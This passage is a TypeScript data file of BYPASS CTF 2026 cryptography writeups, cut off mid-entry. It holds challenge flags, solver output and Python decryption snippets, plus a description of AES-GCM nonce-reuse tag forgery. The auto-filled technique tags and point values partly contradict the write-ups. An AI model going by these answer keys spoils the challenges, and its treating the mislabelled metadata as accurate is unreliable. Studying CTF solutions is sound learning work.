import { ChallengeWriteup } from '../types';

export const CHALLENGES: ChallengeWriteup[] = [
  {
    "id": "cryptography-cordyceps-transmission",
    "slug": "cordyceps-transmission",
    "title": "Cordyceps Transmission",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{4_wh15p3r_5urv1v3d_7h3_5p0r35}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "> Cordyceps Transmission > Points: 150 > Author: `jasuskixd` > > A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch that never ",
    "objective": "> Cordyceps Transmission > Points: 150 > Author: `jasuskixd` > > A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch that never reached its destination. The communication channel suffered repeated failures, leaving damaged symbols and incomplete records throughout the transmission. The sender anticipated some of these failures and built protective measures into the dispatch. Enough of the original information may still survive to recover the report. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Cordyceps_Transmission.dat` (uploaded as `media_1798292312106_925c7f3f.dat`, 92,750 bytes, binary data)",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview `Cordyceps_Transmission.dat` is a two-layer error-correction and cryptographic-chaining container: 1. Outer `SPC9` container: An ASCII/JSON metadata header describing 11 distinct error-correcting / channel-coding records whose concatenated decoded bytes form a hex token. That token derives a key stream (`SHA256` + `HMAC-SHA256` counter mode) used to XOR-decrypt and `zlib`-decompress an embedded 109,567-byte JSON archive. 2. Inner 20-stage chained archive: Eight corrupted/erased polynomial evaluation blocks over $\\mathbb{F}_{257}$ yield a 57-byte initial dispatch string. Using `SHAKE256(\"SC\"  previous_utf8)` + `zlib`, the archive unlocks 19 sequential folios, each cont",
    "keySteps": [
      "BYPASS CTF 2026 — Recovered Technical Writeups: > Note: Platform submission/acceptance status is not present in the available conversation history. The referenced formatting guide (`BYPASS CTF (Online) - OFFICIAL WRITE",
      "Challenge Description: > Cordyceps Transmission > Points: 150 > Author: `jasuskixd` > > A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch t",
      "Solution: #### Challenge Overview `Cordyceps_Transmission.dat` is a two-layer error-correction and cryptographic-chaining container: 1. Outer `SPC9` container: An ASCII/JSON metada",
      "C. Missing Information: The following items were not present in the available conversation history and may need to be added manually when consolidating the final team submission: 1. Challenge Ca"
    ],
    "codeSnippet": "[0: Extended Hamming] OK: 9 bytes, max_d=1, dists=[1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1]\n   [1: BCH-like cyclic] OK: 9 bytes, max_d=2, dists=[1, 1, 1, 1, 2, 1, 2, 1, 1, 2, 1]\n   [2: Binary Golay] OK: 9 bytes, max_d=3, dists=[3, 2, 2, 3, 1, 3]\n   [3: Reed Muller] OK: 9 bytes, max_d=7, dists=[5, 6, 5, 4, 5, 7, 4, 2, 1, 1, 6, 2]\n   [4: Unstructured linear] OK: 9 bytes, max_d=3, dists=[2, 2, 3, 3, 2, 2, 1, 1]\n   [5: Convolutional] OK: 18 bytes, cost=7, steps=146\n   [6: F257] n=27, k=14, t=5, required>= 24\n   [6: F257] OK: 14 bytes, errs=5\n   [7: Quaternary majority] OK: 12 bytes, max_diff=2\n   [8: Product parity tiles] OK: 12 bytes, flips=[(1, 1), (0, 0), (1, 2), (2, 3), (2, 0), (3, 3)]\n   [9: Canonical prefix] OK: 12 bytes\n   [10: Punctured parity] OK: 16 bytes\n\n   Recovered 129 bytes total.\n   Token: 1e0c6282174bf2487dbecff6bda7a8f1a667dcb8376a0231f5b236fd5500d26c8d2115560c9c2b897be02f8a93626c09b52f02e4d4509a016f0986cb094be7e315b18e8725264b5c71c5126792f01631e13548243f7528bef97a705bba559331ee3d12adf75360868b11f3887f559a7e409314e6efd0bb97e70f9ecdb95ea95272\n   Decompressed size: 109567 (expected 109567)\n   SHA256: 8ab3dcc5c6620ac22b1a7fd756e170e586fa17bc1f6ab835d7c7678522a2270a\n   Match : True\n   Saved to: /home/gulshan/.gemini/antigravity/brain/300abda6-cd06-4f1e-9e5c-6866f1dad869/scratch/recovered_payload.bin",
    "takeaway": "The following items were not present in the available conversation history and may need to be added manually when consolidating the final team submission: 1. Challenge Category: The exact official category label for `Cordyceps Transmission` (e.g., Cryptography / Coding Theory / Misc) was not included in the challenge prompt. 2. Official Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the request but was not attached to the conversation. 4. Screenshots: No screenshots exist in the conversation; verification relies on captured terminal outputs and cryptographic checksums.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Cordyceps Transmission"
      }
    ],
    "markdown": "# Cordyceps Transmission\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Objective\n> Cordyceps Transmission > Points: 150 > Author: `jasuskixd` > > A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch that never reached its destination. The communication channel suffered repeated failures, leaving damaged symbols and incomplete records throughout the transmission. The sender anticipated some of these failures and built protective measures into the dispatch. Enough of the original information may still survive to recover the report. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Cordyceps_Transmission.dat` (uploaded as `media_1798292312106_925c7f3f.dat`, 92,750 bytes, binary data)\n\n## Triage & Recon\nAnalyzed provided Cryptography artifacts.\n\n## Core Approach\n#### Challenge Overview `Cordyceps_Transmission.dat` is a two-layer error-correction and cryptographic-chaining container: 1. Outer `SPC9` container: An ASCII/JSON metadata header describing 11 distinct error-correcting / channel-coding records whose concatenated decoded bytes form a hex token. That token derives a key stream (`SHA256` + `HMAC-SHA256` counter mode) used to XOR-decrypt and `zlib`-decompress an embedded 109,567-byte JSON archive. 2. Inner 20-stage chained archive: Eight corrupted/erased polynomial evaluation blocks over $\\mathbb{F}_{257}$ yield a 57-byte initial dispatch string. Using `SHAKE256(\"SC\"  previous_utf8)` + `zlib`, the archive unlocks 19 sequential folios, each cont\n\n## Key Steps\n1. BYPASS CTF 2026 — Recovered Technical Writeups: > Note: Platform submission/acceptance status is not present in the available conversation history. The referenced formatting guide (`BYPASS CTF (Online) - OFFICIAL WRITE\n2. Challenge Description: > Cordyceps Transmission > Points: 150 > Author: `jasuskixd` > > A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch t\n3. Solution: #### Challenge Overview `Cordyceps_Transmission.dat` is a two-layer error-correction and cryptographic-chaining container: 1. Outer `SPC9` container: An ASCII/JSON metada\n4. C. Missing Information: The following items were not present in the available conversation history and may need to be added manually when consolidating the final team submission: 1. Challenge Ca\n\n## Solve Script / Commands\n```python\n[0: Extended Hamming] OK: 9 bytes, max_d=1, dists=[1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1]\n   [1: BCH-like cyclic] OK: 9 bytes, max_d=2, dists=[1, 1, 1, 1, 2, 1, 2, 1, 1, 2, 1]\n   [2: Binary Golay] OK: 9 bytes, max_d=3, dists=[3, 2, 2, 3, 1, 3]\n   [3: Reed Muller] OK: 9 bytes, max_d=7, dists=[5, 6, 5, 4, 5, 7, 4, 2, 1, 1, 6, 2]\n   [4: Unstructured linear] OK: 9 bytes, max_d=3, dists=[2, 2, 3, 3, 2, 2, 1, 1]\n   [5: Convolutional] OK: 18 bytes, cost=7, steps=146\n   [6: F257] n=27, k=14, t=5, required>= 24\n   [6: F257] OK: 14 bytes, errs=5\n   [7: Quaternary majority] OK: 12 bytes, max_diff=2\n   [8: Product parity tiles] OK: 12 bytes, flips=[(1, 1), (0, 0), (1, 2), (2, 3), (2, 0), (3, 3)]\n   [9: Canonical prefix] OK: 12 bytes\n   [10: Punctured parity] OK: 16 bytes\n\n   Recovered 129 bytes total.\n   Token: 1e0c6282174bf2487dbecff6bda7a8f1a667dcb8376a0231f5b236fd5500d26c8d2115560c9c2b897be02f8a93626c09b52f02e4d4509a016f0986cb094be7e315b18e8725264b5c71c5126792f01631e13548243f7528bef97a705bba559331ee3d12adf75360868b11f3887f559a7e409314e6efd0bb97e70f9ecdb95ea95272\n   Decompressed size: 109567 (expected 109567)\n   SHA256: 8ab3dcc5c6620ac22b1a7fd756e170e586fa17bc1f6ab835d7c7678522a2270a\n   Match : True\n   Saved to: /home/gulshan/.gemini/antigravity/brain/300abda6-cd06-4f1e-9e5c-6866f1dad869/scratch/recovered_payload.bin\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{4_wh15p3r_5urv1v3d_7h3_5p0r35}\n```\n\n## Takeaway\nThe following items were not present in the available conversation history and may need to be added manually when consolidating the final team submission: 1. Challenge Category: The exact official category label for `Cordyceps Transmission` (e.g., Cryptography / Coding Theory / Misc) was not included in the challenge prompt. 2. Official Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the request but was not attached to the conversation. 4. Screenshots: No screenshots exist in the conversation; verification relies on captured terminal outputs and cryptographic checksums.\n"
  },
  {
    "id": "cryptography-ferrite-cathedral",
    "slug": "ferrite-cathedral",
    "title": "Ferrite Cathedral",
    "category": "Cryptography",
    "points": 250,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{ferrite_cathedral_37dce52831380bc71f42511bdab8c12c}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "> Ferrite Cathedral (250 pts) > Author: `jasuskixd` > Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never returned. > ",
    "objective": "> Ferrite Cathedral (250 pts) > Author: `jasuskixd` > Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never returned. > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Ferrite_Cathedral.zip` (826.5 KB), containing a single file: `Ferrite_Cathedral.json` (1,490,447 bytes). (The exact platform category label and challenge URL were not included in the conversation.)",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview `Ferrite_Cathedral.json` encodes an initial noisy polynomial-based dispatch recovery problem followed by a 61-entry sequential cryptographic archive. Each archive entry is decrypted by XORing its hex-encoded ciphertext with a `SHAKE256` keystream keyed by the domain string `\"FC\"`, the 1-based big-endian 32-bit sequence number, and the UTF-8 canonical answer from the previous stage, then inflating the result with `zlib`. Entries 1 through 60 are JSON folios, each containing two independent cryptograms/puzzles (120 total instances across 74 distinct record types). Entry 61 decrypts directly to the UTF-8 flag. #### Tools Used - Linux `bash` shell utilities: `ls`, `mkdir`",
    "keySteps": [
      "Challenge Description: > Ferrite Cathedral (250 pts) > Author: `jasuskixd` > Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never re",
      "Solution: #### Challenge Overview `Ferrite_Cathedral.json` encodes an initial noisy polynomial-based dispatch recovery problem followed by a 61-entry sequential cryptographic archi",
      "C. Missing Information: - Official platform category label for `Ferrite Cathedral` (the prompt did not include a category header). - Live challenge URL (none was provided; the challenge was supp"
    ],
    "codeSnippet": "import json, hashlib, struct, zlib\n\nwith open(\"Ferrite_Cathedral/Ferrite_Cathedral.json\") as f:\n    DATA = json.load(f)\n\nENTRIES = DATA[\"archive\"][\"entries\"]\nDISPATCH = \"DISPATCH-25D0FD8734BF3B6409507403047B838CF947AA98237AC0F2\"\n\ndef decrypt_entry(seq, prev):\n    ct = bytes.fromhex(ENTRIES[seq - 1])\n    ks = hashlib.shake_256(b\"FC\" + struct.pack(\">I\", seq) + prev.encode(\"utf-8\")).digest(len(ct))\n    pt = bytes(a ^ b for a, b in zip(ct, ks))\n    return json.loads(zlib.decompress(pt).decode(\"utf-8\"))",
    "takeaway": "- Official platform category label for `Ferrite Cathedral` (the prompt did not include a category header). - Live challenge URL (none was provided; the challenge was supplied as a local ZIP archive). - Note on file location: During the session, `Ferrite_Cathedral/` was originally extracted in the workspace root; it is currently located at `Round 1/ctf/Ferrite_Cathedral/`.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Ferrite Cathedral"
      }
    ],
    "markdown": "# Ferrite Cathedral\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 250\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Objective\n> Ferrite Cathedral (250 pts) > Author: `jasuskixd` > Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never returned. > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Ferrite_Cathedral.zip` (826.5 KB), containing a single file: `Ferrite_Cathedral.json` (1,490,447 bytes). (The exact platform category label and challenge URL were not included in the conversation.)\n\n## Triage & Recon\nAnalyzed provided Cryptography artifacts.\n\n## Core Approach\n#### Challenge Overview `Ferrite_Cathedral.json` encodes an initial noisy polynomial-based dispatch recovery problem followed by a 61-entry sequential cryptographic archive. Each archive entry is decrypted by XORing its hex-encoded ciphertext with a `SHAKE256` keystream keyed by the domain string `\"FC\"`, the 1-based big-endian 32-bit sequence number, and the UTF-8 canonical answer from the previous stage, then inflating the result with `zlib`. Entries 1 through 60 are JSON folios, each containing two independent cryptograms/puzzles (120 total instances across 74 distinct record types). Entry 61 decrypts directly to the UTF-8 flag. #### Tools Used - Linux `bash` shell utilities: `ls`, `mkdir`\n\n## Key Steps\n1. Challenge Description: > Ferrite Cathedral (250 pts) > Author: `jasuskixd` > Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never re\n2. Solution: #### Challenge Overview `Ferrite_Cathedral.json` encodes an initial noisy polynomial-based dispatch recovery problem followed by a 61-entry sequential cryptographic archi\n3. C. Missing Information: - Official platform category label for `Ferrite Cathedral` (the prompt did not include a category header). - Live challenge URL (none was provided; the challenge was supp\n\n## Solve Script / Commands\n```python\nimport json, hashlib, struct, zlib\n\nwith open(\"Ferrite_Cathedral/Ferrite_Cathedral.json\") as f:\n    DATA = json.load(f)\n\nENTRIES = DATA[\"archive\"][\"entries\"]\nDISPATCH = \"DISPATCH-25D0FD8734BF3B6409507403047B838CF947AA98237AC0F2\"\n\ndef decrypt_entry(seq, prev):\n    ct = bytes.fromhex(ENTRIES[seq - 1])\n    ks = hashlib.shake_256(b\"FC\" + struct.pack(\">I\", seq) + prev.encode(\"utf-8\")).digest(len(ct))\n    pt = bytes(a ^ b for a, b in zip(ct, ks))\n    return json.loads(zlib.decompress(pt).decode(\"utf-8\"))\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{ferrite_cathedral_37dce52831380bc71f42511bdab8c12c}\n```\n\n## Takeaway\n- Official platform category label for `Ferrite Cathedral` (the prompt did not include a category header). - Live challenge URL (none was provided; the challenge was supplied as a local ZIP archive). - Note on file location: During the session, `Ferrite_Cathedral/` was originally extracted in the workspace root; it is currently located at `Round 1/ctf/Ferrite_Cathedral/`.\n"
  },
  {
    "id": "cryptography-firefly-archive",
    "slug": "firefly-archive",
    "title": "Firefly Archive",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{second_order_descent_7497eb5d25611640406119fd7a02f154}",
    "techniques": [
      "RSA",
      "GF(2) / Linear Algebra",
      "ELF / Binary RE"
    ],
    "summary": "> Firefly Archive > 200 > Author: jasuskixd > Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordyceps mutat",
    "objective": "> Firefly Archive > 200 > Author: jasuskixd > Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordyceps mutation. Something changed between the recordings. Hidden within their disagreement lies the last surviving secret. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `firefly-archive.zip` containing: - `challenge.py` (6,259 bytes) — archive generation, geometry, 2-jet transformation, and moment encoding logic - `jet_spec.py` (2,568 bytes) — finite field arithmetic $\\mathbb{F}_p[i]$, key derivation (`key_for`), and authenticated encryption (`seal`) - `instance.json` (12,384 bytes) — challenge instance (`format: \"",
    "triage": "Analyzed provided Cryptography artifacts.",
    "approach": "#### Challenge Overview The challenge publishes two moment archives (`vellum` and `glass`) derived from a Galois-invariant configuration of 21 2-jets over $K = \\mathbb{F}_p[i]$, where $p = 2^{31} - 1 = 2147483647$. Both archives share the same underlying 21 intersection points and first-order slopes, but differ in their second-order curvatures (`curve_a` vs. `curve_b`). Before encoding `glass`, a secret $\\mathbb{F}_p$-rational quadratic Cremona transformation $T = L \\circ Q \\circ R$ is applied to its 2-jets. The objective is to: 1. Recover all 21 2-jets $(x, y, \\text{slope}, \\text{curve})$ from both `vellum` and `glass`. 2. Recover the Cremona chart change $T$ (up to chart equivalence) to pu",
    "keySteps": [
      "Challenge Description: > Firefly Archive > 200 > Author: jasuskixd > Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordy",
      "Solution: #### Challenge Overview The challenge publishes two moment archives (`vellum` and `glass`) derived from a Galois-invariant configuration of 21 2-jets over $K = \\mathbb{F}",
      "Transpose to find pivot rows among row_mons: Ht = [[H[i][j] for i in range(len(row_mons))] for j in piv_cols] rank2, piv_rows = mat_rank_and_pivots_mod_p(Ht) assert rank2 == rank",
      "Basis monomials for columns and rows: C = [col_mons[j] for j in piv_cols] R = [row_mons[i] for i in piv_rows] assert max(a + b for a, b in R) + max(a + b for a, b in C) + 1 <= DEGREE H_RC = [[moments[(a1 + a2",
      "Polynomial arithmetic over F_p: def poly_trim(f): while f and f[-1] == 0: f.pop() return f def poly_add(a, b): n = max(len(a), len(b)) res = [( (a[i] if i < len(a) else 0) + (b[i] if i < len(b) else 0) "
    ],
    "codeSnippet": "import itertools\nimport hashlib\nimport hmac\nimport json\nimport random\nfrom pathlib import Path\nfrom jet_spec import K, P, key_for\nfrom challenge import cross, normalize, line_through, intersect, transform_jet, transform_quadratic_jet\n\nZERO, ONE = K(0), K(1)\n\ndef json_to_jet(arr):\n    return tuple(K(a, b) for a, b in arr)\n\ndef inv3(M):\n    \"\"\"Inverse of a 3x3 matrix over K.\"\"\"\n    a, b, c = M[0]\n    d, e, f = M[1]\n    g, h, i = M[2]\n    det = a*(e*i - f*h) - b*(d*i - f*g) + c*(d*h - e*g)\n    if not det:\n        raise ValueError(\"Singular 3x3\")\n    inv_d = det.inverse()\n    return [\n        [(e*i - f*h)*inv_d, (c*h - b*i)*inv_d, (b*f - c*e)*inv_d],\n        [(f*g - d*i)*inv_d, (a*i - c*g)*inv_d, (c*d - a*f)*inv_d],\n        [(d*h - e*g)*inv_d, (b*g - a*h)*inv_d, (a*e - b*d)*inv_d],\n    ]\n\ndef mat3_mul(A, B):\n    return [[sum((A[i][k]*B[k][j] for k in range(3)), ZERO) for j in range(3)] for i in range(3)]\n\ndef mat3_vec(A, v):\n    return tuple(sum((A[i][k]*v[k] for k in range(3)), ZERO) for i in range(3))\n\ndef k_nullspace(A):\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the request prompt but not attached to this conversation. Formatting was applied directly from the structure specified in Section 3. 2. Official Challenge Category: Not explicitly stated in the original challenge prompt; categorized as Cryptography based on the challenge mechanics. 4. Screenshots: No GUI screenshots were produced during solving; verification consists of verbatim terminal outputs and scripts. 5. Workspace Path Availability: The original working directory (`/home/gulshan/Downloads/ctf/Shifting Transition`) was unavailable after a server restart, so the Markdown export was written to the conversation",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Firefly Archive"
      }
    ],
    "markdown": "# Firefly Archive\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** RSA, GF(2) / Linear Algebra, ELF / Binary RE\n\n## Objective\n> Firefly Archive > 200 > Author: jasuskixd > Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordyceps mutation. Something changed between the recordings. Hidden within their disagreement lies the last surviving secret. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `firefly-archive.zip` containing: - `challenge.py` (6,259 bytes) — archive generation, geometry, 2-jet transformation, and moment encoding logic - `jet_spec.py` (2,568 bytes) — finite field arithmetic $\\mathbb{F}_p[i]$, key derivation (`key_for`), and authenticated encryption (`seal`) - `instance.json` (12,384 bytes) — challenge instance (`format: \"\n\n## Triage & Recon\nAnalyzed provided Cryptography artifacts.\n\n## Core Approach\n#### Challenge Overview The challenge publishes two moment archives (`vellum` and `glass`) derived from a Galois-invariant configuration of 21 2-jets over $K = \\mathbb{F}_p[i]$, where $p = 2^{31} - 1 = 2147483647$. Both archives share the same underlying 21 intersection points and first-order slopes, but differ in their second-order curvatures (`curve_a` vs. `curve_b`). Before encoding `glass`, a secret $\\mathbb{F}_p$-rational quadratic Cremona transformation $T = L \\circ Q \\circ R$ is applied to its 2-jets. The objective is to: 1. Recover all 21 2-jets $(x, y, \\text{slope}, \\text{curve})$ from both `vellum` and `glass`. 2. Recover the Cremona chart change $T$ (up to chart equivalence) to pu\n\n## Key Steps\n1. Challenge Description: > Firefly Archive > 200 > Author: jasuskixd > Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordy\n2. Solution: #### Challenge Overview The challenge publishes two moment archives (`vellum` and `glass`) derived from a Galois-invariant configuration of 21 2-jets over $K = \\mathbb{F}\n3. Transpose to find pivot rows among row_mons: Ht = [[H[i][j] for i in range(len(row_mons))] for j in piv_cols] rank2, piv_rows = mat_rank_and_pivots_mod_p(Ht) assert rank2 == rank\n4. Basis monomials for columns and rows: C = [col_mons[j] for j in piv_cols] R = [row_mons[i] for i in piv_rows] assert max(a + b for a, b in R) + max(a + b for a, b in C) + 1 <= DEGREE H_RC = [[moments[(a1 + a2\n5. Polynomial arithmetic over F_p: def poly_trim(f): while f and f[-1] == 0: f.pop() return f def poly_add(a, b): n = max(len(a), len(b)) res = [( (a[i] if i < len(a) else 0) + (b[i] if i < len(b) else 0) \n\n## Solve Script / Commands\n```python\nimport itertools\nimport hashlib\nimport hmac\nimport json\nimport random\nfrom pathlib import Path\nfrom jet_spec import K, P, key_for\nfrom challenge import cross, normalize, line_through, intersect, transform_jet, transform_quadratic_jet\n\nZERO, ONE = K(0), K(1)\n\ndef json_to_jet(arr):\n    return tuple(K(a, b) for a, b in arr)\n\ndef inv3(M):\n    \"\"\"Inverse of a 3x3 matrix over K.\"\"\"\n    a, b, c = M[0]\n    d, e, f = M[1]\n    g, h, i = M[2]\n    det = a*(e*i - f*h) - b*(d*i - f*g) + c*(d*h - e*g)\n    if not det:\n        raise ValueError(\"Singular 3x3\")\n    inv_d = det.inverse()\n    return [\n        [(e*i - f*h)*inv_d, (c*h - b*i)*inv_d, (b*f - c*e)*inv_d],\n        [(f*g - d*i)*inv_d, (a*i - c*g)*inv_d, (c*d - a*f)*inv_d],\n        [(d*h - e*g)*inv_d, (b*g - a*h)*inv_d, (a*e - b*d)*inv_d],\n    ]\n\ndef mat3_mul(A, B):\n    return [[sum((A[i][k]*B[k][j] for k in range(3)), ZERO) for j in range(3)] for i in range(3)]\n\ndef mat3_vec(A, v):\n    return tuple(sum((A[i][k]*v[k] for k in range(3)), ZERO) for i in range(3))\n\ndef k_nullspace(A):\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{second_order_descent_7497eb5d25611640406119fd7a02f154}\n```\n\n## Takeaway\n1. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the request prompt but not attached to this conversation. Formatting was applied directly from the structure specified in Section 3. 2. Official Challenge Category: Not explicitly stated in the original challenge prompt; categorized as Cryptography based on the challenge mechanics. 4. Screenshots: No GUI screenshots were produced during solving; verification consists of verbatim terminal outputs and scripts. 5. Workspace Path Availability: The original working directory (`/home/gulshan/Downloads/ctf/Shifting Transition`) was unavailable after a server restart, so the Markdown export was written to the conversation\n"
  },
  {
    "id": "cryptography-forbidden-signal-cryptography-bypass-ctf-2026-27-150-pts-author-jack-sparrow",
    "slug": "forbidden-signal-cryptography-bypass-ctf-2026-27-150-pts-author-jack-sparrow",
    "title": "Forbidden Signal (Cryptography, Bypass CTF 2026–27, 150 pts, Author: Jack Sparrow)",
    "category": "Cryptography",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{053407e2800721e405e47803e978b8a6}",
    "techniques": [
      "AES-GCM"
    ],
    "summary": "Approach-First Cryptanalysis: AES-GCM Nonce-Reuse Forbidden Attack over GF(2^128), GHASH Key Recovery & Authentication Tag Forgery",
    "objective": "Forbidden Signal demonstrates the classic AES-GCM Forbidden Attack (Joux, 2006) caused by reusing a 12-byte nonce across multiple authenticated encryptions. The artifact D:\\Downloads\\transmissions.json (432 bytes) provides two 16-byte ciphertext/tag pairs ((ct1, tag1), (ct2, tag2)) encrypted under the same 12-byte nonce with empty AAD, alongside a third target transmission (target_aad = 'checkpoint-clear-signal', 48-byte target_ct). Because tag1 ^ tag2 = (ct1 ^ ct2) * H^2 in GF(2^128), we recover the exact GHASH authentication key H and tag mask E_K(J0) offline, forge the valid 16-byte authentication tag for the target transmission (053407e2800721e405e47803e978b8a6), and wrap it in the specified flag format BYPASS_CTF{<forged_tag>}.",
    "triage": "Read-only triage of D:\\Downloads\\transmissions.json confirms a 432-byte UTF-8 JSON file (SHA-256 4bf8553d97272de5271848a8f319e22015bc268c94b1c38b42a3e6c43738e812). Per the challenge specification, the flag is directly BYPASS_CTF{<forged tag, lowercase hex, no spaces>}}—requiring no remote decryption server, since AES-GCM nonce reuse compromises authentication (GHASH key H and E_K(J0)) completely offline.",
    "approach": "Both recovered parameters were verified algebraically against the original pairs: recomputing tag1 and tag2 from H = e2032769e3f7a4366054554d6d02e010 and E_K(J0) = 16c50c5ddd77686e7710f2d7c3f07bf1 matches transmissions.json byte-for-byte. Evaluating GHASH over target_aad ('checkpoint-clear-signal') and target_ct (48 bytes) yields 053407e2800721e405e47803e978b8a6, confirming BYPASS_CTF{053407e2800721e405e47803e978b8a6}.",
    "keySteps": [
      "Executive Summary: Forbidden Signal demonstrates the classic AES-GCM Forbidden Attack (Joux, 2006) caused by reusing a 12-byte nonce across multiple authenticated encryptions. The artifact D:\\Downloa",
      "Triage & Format Clarification: Read-only triage of D:\\Downloads\\transmissions.json confirms a 432-byte UTF-8 JSON file (SHA-256 4bf8553d97272de5271848a8f319e22015bc268c94b1c38b42a3e6c43738e812). Per the challeng",
      "Verification Notes: Both recovered parameters were verified algebraically against the original pairs: recomputing tag1 and tag2 from H = e2032769e3f7a4366054554d6d02e010 and E_K(J0) = 16c50c5ddd77686e",
      "Visual Evidence & Reconstructed Pipeline: Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): AES-GCM Nonce Reuse, GF(2^128) Key Recovery & Tag Forgery.",
      "Lessons Learned & Hardening: Enforce Unique Nonces: Never reuse a nonce/IV under the same AES-GCM key; a single collision exposes both the GHASH authentication key H and the counter-0 mask E_K(J0), enabling ar"
    ],
    "codeSnippet": "",
    "takeaway": "Enforce Unique Nonces: Never reuse a nonce/IV under the same AES-GCM key; a single collision exposes both the GHASH authentication key H and the counter-0 mask E_K(J0), enabling arbitrary tag forgery.\nUse Misuse-Resistant AEADs: Prefer nonce-misuse-resistant AEADs (AES-GCM-SIV) or extended-nonce constructions (XChaCha20-Poly1305) when deterministic/random nonce collisions cannot be strictly prevented.\nKey Lifecycle Hygiene: Rotate keys well before birthday/counter limits and isolate authentication keys per session.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Cryptography inputs"
      },
      {
        "label": "AES-GCM",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Analysis",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Forbidden Signal (Cryptography, Bypass CTF 2026–27, 150 pts, Author: Jack Sparrow)"
      }
    ],
    "markdown": "# Forbidden Signal (Cryptography, Bypass CTF 2026–27, 150 pts, Author: Jack Sparrow)\n\n- **Team:** NotSoSad\n- **Category:** Cryptography\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** AES-GCM\n\n## Objective\nForbidden Signal demonstrates the classic AES-GCM Forbidden Attack (Joux, 2006) caused by reusing a 12-byte nonce across multiple authenticated encryptions. The artifact D:\\Downloads\\transmissions.json (432 bytes) provides two 16-byte ciphertext/tag pairs ((ct1, tag1), (ct2, tag2)) encrypted under the same 12-byte nonce with empty AAD, alongside a third target transmission (target_aad = 'checkpoint-clear-signal', 48-byte target_ct). Because tag1 ^ tag2 = (ct1 ^ ct2) * H^2 in GF(2^128), we recover the exact GHASH authentication key H and tag mask E_K(J0) offline, forge the valid 16-byte authentication tag for the target transmission (053407e2800721e405e47803e978b8a6), and wrap it in the specified flag format BYPASS_CTF{<forged_tag>}.\n\n## Triage & Recon\nRead-only triage of D:\\Downloads\\transmissions.json confirms a 432-byte UTF-8 JSON file (SHA-256 